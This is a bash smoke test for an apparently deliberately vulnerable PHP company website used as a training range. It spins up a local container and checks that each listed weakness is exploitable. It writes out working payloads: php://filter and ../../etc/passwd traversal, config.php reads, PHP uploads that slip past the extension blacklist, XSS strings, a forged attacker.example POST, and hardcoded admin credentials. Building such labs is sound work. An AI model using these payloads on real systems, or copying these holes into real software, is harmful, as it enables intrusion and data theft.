#!/usr/bin/env bash
#
# Smoke test for the corporate website.
#
# Builds a throwaway php:7.4-apache container from the working tree, loads
# every page of the site and then confirms that each entry documented in
# VULNERABILITIES.md is reachable. Exits non-zero if any check fails.
#
#   tests/smoke.sh                       healthcare sample (build/sample/site.json)
#   tests/smoke.sh path/to/site.json     any generated company profile
#
# Environment:
#   SITE_JSON   site data file (same as the first argument)
#   PORT        host port to publish            (default 18081)
#   NAME        container name                  (default bwtest-website-smoke)
#   IMAGE       base image                      (default php:7.4-apache)
#   KEEP=1      leave the container running afterwards for manual inspection
#   VERBOSE=1   list passing checks as well as failures

set -u

HERE="$(cd "$(dirname "$0")" && pwd)"
APP="$(cd "$HERE/.." && pwd)"
REPO="$(cd "$APP/../.." && pwd)"

SITE_JSON="${1:-${SITE_JSON:-$REPO/build/sample/site.json}}"
PORT="${PORT:-18081}"
NAME="${NAME:-bwtest-website-smoke}"
IMAGE="${IMAGE:-php:7.4-apache}"
BASE="http://127.0.0.1:$PORT"

PASS=0
FAIL=0
CODE=000
PHP_DIAG='<b>(Warning|Notice|Deprecated|Fatal error|Parse error)</b>:'

die() { echo "smoke: $*" >&2; exit 2; }

command -v docker >/dev/null 2>&1 || die "docker is required"
command -v curl   >/dev/null 2>&1 || die "curl is required"
[ -r "$SITE_JSON" ] || die "site data not found: $SITE_JSON"

WORK="$(mktemp -d "${TMPDIR:-/tmp}/bw-website-smoke.XXXXXX")" || die "cannot create a work directory"

cleanup() {
    if [ "${KEEP:-0}" = 1 ]; then
        echo "Container $NAME left running at $BASE (docker rm -f $NAME to remove)"
    else
        docker rm -f "$NAME" >/dev/null 2>&1
    fi
    rm -rf "$WORK"
}
trap cleanup EXIT

# --------------------------------------------------------------- reporting --

section() { printf '\n== %s\n' "$1"; }

ok() {
    PASS=$((PASS + 1))
    if [ "${VERBOSE:-0}" = 1 ]; then printf '  ok    %s\n' "$1"; fi
}

bad() {
    FAIL=$((FAIL + 1))
    printf '  FAIL  %s\n' "$1"
    if [ -n "${2:-}" ]; then printf '        %s\n' "$2"; fi
}

# ------------------------------------------------------------ http helpers --

# fetch <path> [curl options]   body -> $WORK/body, headers -> $WORK/head, status -> $CODE
fetch() {
    local path="$1"
    shift
    : > "$WORK/body"
    : > "$WORK/head"
    CODE="$(curl -s -g --max-time 30 -o "$WORK/body" -D "$WORK/head" -w '%{http_code}' "$@" "$BASE$path")"
}

# page <path>   expects 200, a complete HTML document and no PHP diagnostics
page() {
    fetch "$1"
    if [ "$CODE" != 200 ]; then
        bad "GET $1" "status $CODE, expected 200"
    elif grep -Eq "$PHP_DIAG" "$WORK/body"; then
        bad "GET $1" "PHP diagnostic in output: $(grep -Eo "$PHP_DIAG.{0,140}" "$WORK/body" | head -1)"
    elif ! grep -q '</html>' "$WORK/body"; then
        bad "GET $1" "document is incomplete"
    elif ! grep -q 'class="site-footer' "$WORK/body"; then
        bad "GET $1" "site layout is missing"
    else
        ok "GET $1"
    fi
}

# status <code> <path> [curl options]
status() {
    local want="$1" path="$2"
    shift 2
    fetch "$path" "$@"
    if [ "$CODE" = "$want" ]; then ok "$path -> $want"; else bad "$path" "status $CODE, expected $want"; fi
}

# body_has <label> <fixed string>      body_has_re <label> <extended regex>
body_has()    { if grep -Fq -- "$2" "$WORK/body"; then ok "$1"; else bad "$1" "response does not contain: $2"; fi; }
body_has_re() { if grep -Eq -- "$2" "$WORK/body"; then ok "$1"; else bad "$1" "response does not match: $2"; fi; }
body_lacks()  { if grep -Fq -- "$2" "$WORK/body"; then bad "$1" "response unexpectedly contains: $2"; else ok "$1"; fi; }

# head_has <label> <case-insensitive regex>      head_lacks <label> <case-insensitive regex>
head_has()   { if grep -Eiq -- "$2" "$WORK/head"; then ok "$1"; else bad "$1" "no response header matching: $2"; fi; }
head_lacks() { if grep -Eiq -- "$2" "$WORK/head"; then bad "$1" "unexpected response header: $(grep -Ei -- "$2" "$WORK/head" | head -1 | tr -d '\r')"; else ok "$1"; fi; }

b64decode() {
    if printf 'YQ==' | base64 --decode >/dev/null 2>&1; then base64 --decode; else openssl base64 -d -A; fi
}

in_container() { docker exec "$NAME" sh -c "$1"; }

# ---------------------------------------------------------- start the site --

echo "Site data:  $SITE_JSON"
echo "Container:  $NAME ($IMAGE) on $BASE"

docker rm -f "$NAME" >/dev/null 2>&1
docker create --name "$NAME" -p "$PORT:80" -e BW_SITE_JSON=/etc/battleworld/site.json "$IMAGE" >/dev/null \
    || die "could not create the container (is port $PORT in use?)"

mkdir -p "$WORK/battleworld"
cp "$SITE_JSON" "$WORK/battleworld/site.json"
chmod 755 "$WORK/battleworld"
chmod 644 "$WORK/battleworld/site.json"

docker cp "$WORK/battleworld" "$NAME:/etc/" >/dev/null               || die "could not copy the site data"
docker cp "$APP/." "$NAME:/var/www/website" >/dev/null               || die "could not copy the website"
docker cp "$HERE/apache-test.conf" "$NAME:/etc/apache2/sites-available/000-default.conf" >/dev/null \
    || die "could not copy the Apache configuration"
docker start "$NAME" >/dev/null || die "could not start the container (is port $PORT in use?)"

# Start from a clean runtime state and hand the two writable trees to www-data,
# as the provisioning scripts do.
in_container '
    cd /var/www/website || exit 1
    rm -f data/*.csv data/announcement.html data/brochures/*.pdf data/brochures/.rendered
    find public/uploads -type f ! -name .gitkeep -delete
    chmod -R a+rX .
    chown -R www-data:www-data data public/uploads
' || die "could not prepare the container"

ready=0
for _ in $(seq 1 60); do
    if curl -s -o /dev/null --max-time 2 "$BASE/assets/css/site.css"; then ready=1; break; fi
    sleep 0.5
done
[ "$ready" = 1 ] || { docker logs --tail 30 "$NAME" >&2; die "the site did not start"; }

EMPLOYEES="$(in_container 'php -r "\$s = json_decode(file_get_contents(\"/etc/battleworld/site.json\"), true); echo count(\$s[\"employees\"]);"')"
COMPANY="$(in_container 'php -r "\$s = json_decode(file_get_contents(\"/etc/battleworld/site.json\"), true); echo \$s[\"company\"][\"name\"];"')"
echo "Company:    $COMPANY ($EMPLOYEES employees)"

# ------------------------------------------------------------------ source --

section "Source"

if in_container 'test -L /var/www/website/public/data && test "$(readlink /var/www/website/public/data)" = ../data'; then
    ok "public/data links to ../data"
else
    bad "public/data links to ../data" "the symlink was lost when the tree was copied"
fi

if in_container 'test -f /var/www/website/public/backups/.htaccess && grep -q "+Indexes" /var/www/website/public/backups/.htaccess'; then
    ok "public/backups/.htaccess enables listings"
else
    bad "public/backups/.htaccess enables listings"
fi

LINT="$(in_container 'find /var/www/website -name "*.php" -print0 | xargs -0 -n1 php -l 2>&1 | grep -v "^No syntax errors"')"
if [ -z "$LINT" ]; then ok "php -l on every PHP file"; else bad "php -l on every PHP file" "$LINT"; fi

# ------------------------------------------------------------------- pages --

section "Pages"

for path in / /about /services /team /news /careers /careers/apply /locations /contact /faq \
            /privacy /terms /security /search '/search?q=team' /newsletter /staff/; do
    page "$path"
done

fetch /sitemap.xml
if [ "$CODE" = 200 ]; then ok "/sitemap.xml -> 200"; else bad "/sitemap.xml" "status $CODE, expected 200"; fi
head_has "/sitemap.xml is served as XML" '^content-type: (application|text)/xml'

grep -o '<loc>[^<]*</loc>' "$WORK/body" | sed -E 's#</?loc>##g; s#^https?://[^/]+##; s#^$#/#' > "$WORK/sitemap"
SITEMAP_URLS="$(wc -l < "$WORK/sitemap" | tr -d ' ')"
for kind in services news careers; do
    if grep -Eq "^/$kind/[^/]+$" "$WORK/sitemap"; then
        ok "sitemap lists /$kind/ detail pages"
    else
        bad "sitemap lists /$kind/ detail pages" "none found"
    fi
done
while IFS= read -r path; do
    page "$path"
done < "$WORK/sitemap"
echo "  checked $SITEMAP_URLS sitemap URLs"

FIRST_JOB="$(grep -E '^/careers/[^/]+$' "$WORK/sitemap" | head -1 | sed 's#^/careers/##')"
if [ -n "$FIRST_JOB" ]; then page "/careers/apply?role=$FIRST_JOB"; fi

fetch /robots.txt
if [ "$CODE" = 200 ]; then ok "/robots.txt -> 200"; else bad "/robots.txt" "status $CODE, expected 200"; fi
head_has "/robots.txt is text/plain" '^content-type: text/plain'
body_has "/robots.txt names the sitemap" 'Sitemap: '

for path in /.well-known/security.txt /security.txt; do
    fetch "$path"
    if [ "$CODE" = 200 ]; then ok "$path -> 200"; else bad "$path" "status $CODE, expected 200"; fi
    body_has "$path has a Contact field" 'Contact: mailto:'
    body_has "$path has an Expires field" 'Expires: '
done

for path in /favicon.svg /favicon.ico /logo.svg; do
    fetch "$path"
    if [ "$CODE" = 200 ] && grep -q '<svg' "$WORK/body"; then ok "$path is an SVG"; else bad "$path is an SVG" "status $CODE"; fi
done

status 200 /assets/css/site.css
status 200 /assets/js/site.js

fetch /leadership
if [ "$CODE" = 301 ]; then ok "/leadership redirects to /team"; else bad "/leadership redirects to /team" "status $CODE"; fi

for doc in company-overview.pdf services-guide.pdf press-kit.pdf; do
    fetch "/download.php?file=$doc"
    if [ "$CODE" = 200 ] && [ "$(head -c 5 "$WORK/body")" = "%PDF-" ] && grep -Eiq '^content-type: application/pdf' "$WORK/head"; then
        ok "brochure $doc is a PDF"
    else
        bad "brochure $doc is a PDF" "status $CODE"
    fi
done
fetch /about
for doc in company-overview.pdf services-guide.pdf press-kit.pdf; do
    body_has "/about links to $doc" "download.php?file=$doc"
done

# Nothing may be loaded from another host.
fetch /
if grep -Eiq '<(script|img|iframe|source|video)[^>]+src="(https?:)?//|<link[^>]+rel="(stylesheet|preload|preconnect|dns-prefetch)"[^>]+href="(https?:)?//' "$WORK/body"; then
    bad "home page loads no remote assets" "$(grep -Eio '<(script|img|link)[^>]+(src|href)="(https?:)?//[^"]+' "$WORK/body" | head -1)"
else
    ok "home page loads no remote assets"
fi
fetch /assets/css/site.css
if grep -Eiq '@import|url\( *["'"'"']?(https?:)?//' "$WORK/body"; then
    bad "stylesheet loads no remote assets"
else
    ok "stylesheet loads no remote assets"
fi

# The page sweep must not have logged a single PHP error.
PHP_LOG="$(docker logs "$NAME" 2>&1 | grep -E 'PHP (Warning|Notice|Deprecated|Fatal error|Parse error)' | head -3)"
if [ -z "$PHP_LOG" ]; then ok "no PHP errors logged while loading pages"; else bad "no PHP errors logged while loading pages" "$PHP_LOG"; fi

section "Not found"

for path in /no-such-page /services/no-such-service /news/no-such-article /careers/no-such-role; do
    fetch "$path"
    if [ "$CODE" = 404 ] && grep -q 'class="site-footer' "$WORK/body" && ! grep -Eq "$PHP_DIAG" "$WORK/body"; then
        ok "$path -> styled 404"
    else
        bad "$path -> styled 404" "status $CODE"
    fi
done
status 404 '/download.php?file=no-such-document.pdf'

# -------------------------------------------------------------- weaknesses --
# One section per entry in VULNERABILITIES.md.

section "WEB-01 local file inclusion (index.php, page)"

fetch '/index.php?page=php://filter/convert.base64-encode/resource=../src/config'
grep -Eo '[A-Za-z0-9+/]{200,}={0,2}' "$WORK/body" | head -1 | b64decode > "$WORK/decoded" 2>/dev/null
if grep -q "smtp-relay" "$WORK/decoded" && grep -q "'password'" "$WORK/decoded"; then
    ok "php://filter returns the source of src/config.php"
else
    bad "php://filter returns the source of src/config.php" "status $CODE"
fi
fetch '/index.php?page=../../../../etc/passwd'
body_has "directory traversal reads /etc/passwd" 'root:x:0:0'
fetch '/?page=../src/config'
if [ "$CODE" = 200 ]; then ok "relative include of ../src/config"; else bad "relative include of ../src/config" "status $CODE"; fi

section "WEB-02 arbitrary file read (download.php, file)"

fetch '/download.php?file=../../src/config.php'
body_has "download.php returns src/config.php" "'password'"
fetch '/download.php?file=../../../../../etc/passwd'
body_has "download.php returns /etc/passwd" 'root:x:0:0'
fetch '/download.php?file=../../public/admin/index.php'
body_has "download.php returns the content manager source" "define('ADMIN_PASS'"

section "WEB-03 unrestricted upload (careers application, resume)"

printf '%s\n' "<?php echo 'bw-smoke-' . (6 * 7) . '-' . basename(__FILE__); ?>" > "$WORK/payload"

upload() {   # upload <stored filename>
    fetch /careers/apply \
        --form-string 'name=Smoke Test' \
        --form-string 'email=smoke.test@example.com' \
        --form-string 'phone=(555) 010-0100' \
        --form-string 'position=General application' \
        --form-string 'note=Automated smoke test.' \
        -F "resume=@$WORK/payload;filename=$1;type=application/pdf"
}

upload smoke-resume.pdf
if [ "$CODE" = 200 ] && grep -Fq '/uploads/resumes/smoke-resume.pdf' "$WORK/body"; then
    ok "application accepted, confirmation shows the stored path"
else
    bad "application accepted, confirmation shows the stored path" "status $CODE"
fi

upload smoke-resume.php
body_has ".php upload is refused by the blacklist" 'That file type is not accepted'
status 404 /uploads/resumes/smoke-resume.php

for name in smoke-resume.phtml smoke-resume.pHp smoke-resume.php5 smoke-resume.phar smoke-resume.pht smoke-cv.php.pdf; do
    upload "$name"
    if ! grep -Fq "/uploads/resumes/$name" "$WORK/body"; then
        bad "upload of $name is stored" "confirmation page does not show the path (status $CODE)"
        continue
    fi
    fetch "/uploads/resumes/$name"
    if grep -Fq "bw-smoke-42-$name" "$WORK/body"; then
        ok "$name is stored and executes"
    else
        bad "$name is stored and executes" "status $CODE, body: $(head -c 80 "$WORK/body")"
    fi
done

fetch /uploads/resumes/smoke-resume.pdf
body_has "a plain .pdf upload is served, not executed" '<?php echo'
fetch '/index.php?page=uploads/resumes/smoke-resume.pdf'
body_has "the same file executes through the page include (WEB-01)" 'bw-smoke-42-smoke-resume.pdf'

section "WEB-04 reflected cross-site scripting (search, q)"

fetch /search -G --data-urlencode 'q=<script>bwsmoke(1)</script>'
body_has "search heading reflects q unescaped" 'Search results for "<script>bwsmoke(1)</script>"'

section "WEB-05 reflected cross-site scripting (contact confirmation, name)"

fetch /contact \
    --data-urlencode 'send=1' \
    --data-urlencode 'name=<img src=x onerror=bwsmoke(2)>' \
    --data-urlencode 'email=smoke.test@example.com' \
    --data-urlencode 'topic=Website feedback' \
    --data-urlencode 'message=Automated smoke test message.'
body_has "confirmation reflects name unescaped (POST)" 'Thank you, <img src=x onerror=bwsmoke(2)>.'

fetch /contact -G \
    --data-urlencode 'send=1' \
    --data-urlencode 'name=<svg onload=bwsmoke(3)>' \
    --data-urlencode 'email=smoke.test@example.com' \
    --data-urlencode 'message=Automated smoke test message.'
body_has "confirmation reflects name unescaped (GET link)" 'Thank you, <svg onload=bwsmoke(3)>.'

section "WEB-06 hidden paths in robots.txt"

fetch /robots.txt
for dir in /admin/ /backups/ /data/ /staff/; do
    body_has "robots.txt discloses $dir" "Disallow: $dir"
done

section "WEB-07 unlinked staff directory"

fetch /staff/
STAFF_ROWS="$(grep -c 'href="mailto:[^"]*">[^<]*</a></td>' "$WORK/body")"
if [ "$CODE" = 200 ] && [ "$STAFF_ROWS" = "$EMPLOYEES" ]; then
    ok "/staff/ lists all $EMPLOYEES employees with email and phone"
else
    bad "/staff/ lists every employee" "status $CODE, $STAFF_ROWS rows for $EMPLOYEES employees"
fi
body_has "/staff/ is marked for internal use" 'For internal use only'
fetch /
body_lacks "/staff/ is not linked from the public site" 'href="/staff'
fetch /sitemap.xml
if grep -Eq '/staff/?</loc>' "$WORK/body"; then
    bad "/staff/ is not in the sitemap"
else
    ok "/staff/ is not in the sitemap"
fi

section "WEB-08 phpinfo page"

fetch /info.php
body_has_re "/info.php exposes phpinfo()" 'PHP Version 7\.4'
body_has "/info.php shows the server environment" 'DOCUMENT_ROOT'

section "WEB-09 form submissions stored in the web root"

fetch /data/contact_submissions.csv
if [ "$CODE" = 200 ] && [ "$(wc -l < "$WORK/body" | tr -d ' ')" -gt 5 ] && head -1 "$WORK/body" | grep -q '^received_at,name,email'; then
    ok "/data/contact_submissions.csv downloads with inquiries"
else
    bad "/data/contact_submissions.csv downloads with inquiries" "status $CODE"
fi
body_has "inquiries posted through the form are in the file" 'smoke.test@example.com'
fetch /data/newsletter.csv
if [ "$CODE" = 200 ] && [ "$(wc -l < "$WORK/body" | tr -d ' ')" -gt 5 ] && head -1 "$WORK/body" | grep -q '^subscribed_at,email'; then
    ok "/data/newsletter.csv downloads with subscribers"
else
    bad "/data/newsletter.csv downloads with subscribers" "status $CODE"
fi
fetch /newsletter --data-urlencode 'email=smoke.subscriber@example.com'
body_has "newsletter signup is accepted" 'Thank you for subscribing'
fetch /data/newsletter.csv
body_has "newsletter signup lands in the public CSV" 'smoke.subscriber@example.com'
fetch /data/applications.csv
body_has "job applications are recorded in /data/applications.csv" '/uploads/resumes/smoke-resume.phtml'

section "WEB-10 directory listing (/backups/, /data/)"

in_container 'echo "-- smoke test placeholder dump" > /var/www/website/public/backups/smoke-test.sql'
fetch /backups/
body_has "/backups/ has directory listing enabled" 'Index of /backups'
body_has "/backups/ lists files dropped by provisioning" 'href="smoke-test.sql"'
status 200 /backups/smoke-test.sql
in_container 'rm -f /var/www/website/public/backups/smoke-test.sql'
fetch /data/
body_has "/data/ lists contact_submissions.csv" 'href="contact_submissions.csv"'
body_has "/data/ lists newsletter.csv" 'href="newsletter.csv"'

section "WEB-11 verbose errors"

fetch '/search?q[]=1'
body_has "errors are displayed with full file paths" '/var/www/website/src/pages/search.php'
fetch '/index.php?page=no-such-page'
body_has_re "failed include discloses the include path" 'Failed opening .no-such-page\.php. for inclusion \(include_path='
if docker logs "$NAME" 2>&1 | grep -q 'PHP Warning'; then
    ok "PHP errors are also written to the Apache error log"
else
    bad "PHP errors are also written to the Apache error log"
fi

section "WEB-12 credentials in src/config.php"

fetch '/download.php?file=../../src/config.php'
body_has "mail relay host is in the configuration" "smtp-relay.corp.battleworld.lan"
body_has_re "mail relay account and password are in the configuration" "'username' +=> +'svc_webmail'"
body_has_re "a non-empty relay password is stored in clear text" "'password' +=> +'[^']{8,}'"
body_has_re "administrator notification address is in the configuration" "'notify_to' +=> +'[^']+@[^']+'"

section "WEB-13 content manager with hardcoded credentials (admin/index.php)"

JAR="$WORK/cookies"
fetch /admin/
body_has "/admin/ shows a sign-in form" 'name="password"'

fetch /admin/ -c "$JAR" --data-urlencode 'username=webadmin' --data-urlencode 'password=not-the-password'
body_has "wrong password is rejected" 'The username or password is incorrect.'

fetch /admin/ -c "$JAR" --data-urlencode 'username=webadmin' --data-urlencode 'password=Battleworld#Web1'
if [ "$CODE" = 302 ]; then ok "hardcoded credentials are accepted"; else bad "hardcoded credentials are accepted" "status $CODE, expected 302"; fi
cp "$WORK/head" "$WORK/login-head"

fetch '/admin/?view=submissions' -b "$JAR"
body_has "content manager shows contact submissions" 'smoke.test@example.com'
fetch '/admin/?view=newsletter' -b "$JAR"
body_has "content manager shows the newsletter list" 'smoke.subscriber@example.com'
fetch '/admin/?view=submissions'
body_lacks "submissions are hidden without a session" 'smoke.test@example.com'

section "WEB-14 stored cross-site scripting (homepage announcement)"

fetch '/admin/?view=announcement' -b "$JAR" \
    --data-urlencode 'announcement=Our offices close early on Friday. <script>bwsmoke(4)</script>'
body_has "announcement is saved" 'The homepage announcement has been updated.'
fetch /
body_has "announcement is rendered unescaped on the home page" 'Our offices close early on Friday. <script>bwsmoke(4)</script>'
fetch /data/announcement.html
body_has "announcement is stored in the web-readable data directory" '<script>bwsmoke(4)</script>'

section "WEB-15 no cross-site request forgery protection"

fetch '/admin/?view=announcement' -b "$JAR"
if grep -Eiq 'name="[^"]*(csrf|token|nonce)' "$WORK/body"; then
    bad "announcement form carries no anti-forgery token"
else
    ok "announcement form carries no anti-forgery token"
fi
fetch '/admin/?view=announcement' -b "$JAR" \
    -H 'Origin: https://attacker.example' -H 'Referer: https://attacker.example/offer.html' \
    --data-urlencode 'announcement=<b>bwsmoke-cross-site</b>'
fetch /
body_has "a cross-site POST changes the announcement" '<b>bwsmoke-cross-site</b>'
fetch /contact
if grep -Eiq 'name="[^"]*(csrf|token|nonce)' "$WORK/body"; then
    bad "public forms carry no anti-forgery token"
else
    ok "public forms carry no anti-forgery token"
fi

fetch '/admin/?view=announcement' -b "$JAR" --data-urlencode 'announcement='
fetch /
body_lacks "announcement can be cleared again" 'bwsmoke'

section "WEB-16 missing hardening (headers, session cookie, banners)"

fetch /
head_has   "X-Powered-By is sent" '^x-powered-by: PHP/7\.4'
head_has   "Server banner includes the Apache version" '^server: Apache/2\.4'
head_lacks "no Content-Security-Policy" '^content-security-policy'
head_lacks "no X-Frame-Options" '^x-frame-options'
head_lacks "no X-Content-Type-Options" '^x-content-type-options'
head_lacks "no Strict-Transport-Security" '^strict-transport-security'
head_lacks "no Referrer-Policy" '^referrer-policy'
if grep -Ei '^set-cookie: PHPSESSID=' "$WORK/login-head" | grep -Eiq 'httponly|secure|samesite'; then
    bad "session cookie has no HttpOnly, Secure or SameSite attribute" "$(grep -Ei '^set-cookie:' "$WORK/login-head" | tr -d '\r')"
elif grep -Eiq '^set-cookie: PHPSESSID=' "$WORK/login-head"; then
    ok "session cookie has no HttpOnly, Secure or SameSite attribute"
else
    bad "session cookie has no HttpOnly, Secure or SameSite attribute" "no session cookie was set"
fi

# ----------------------------------------------------------------- summary --

printf '\n%s: %d passed, %d failed\n' "$COMPANY" "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ]
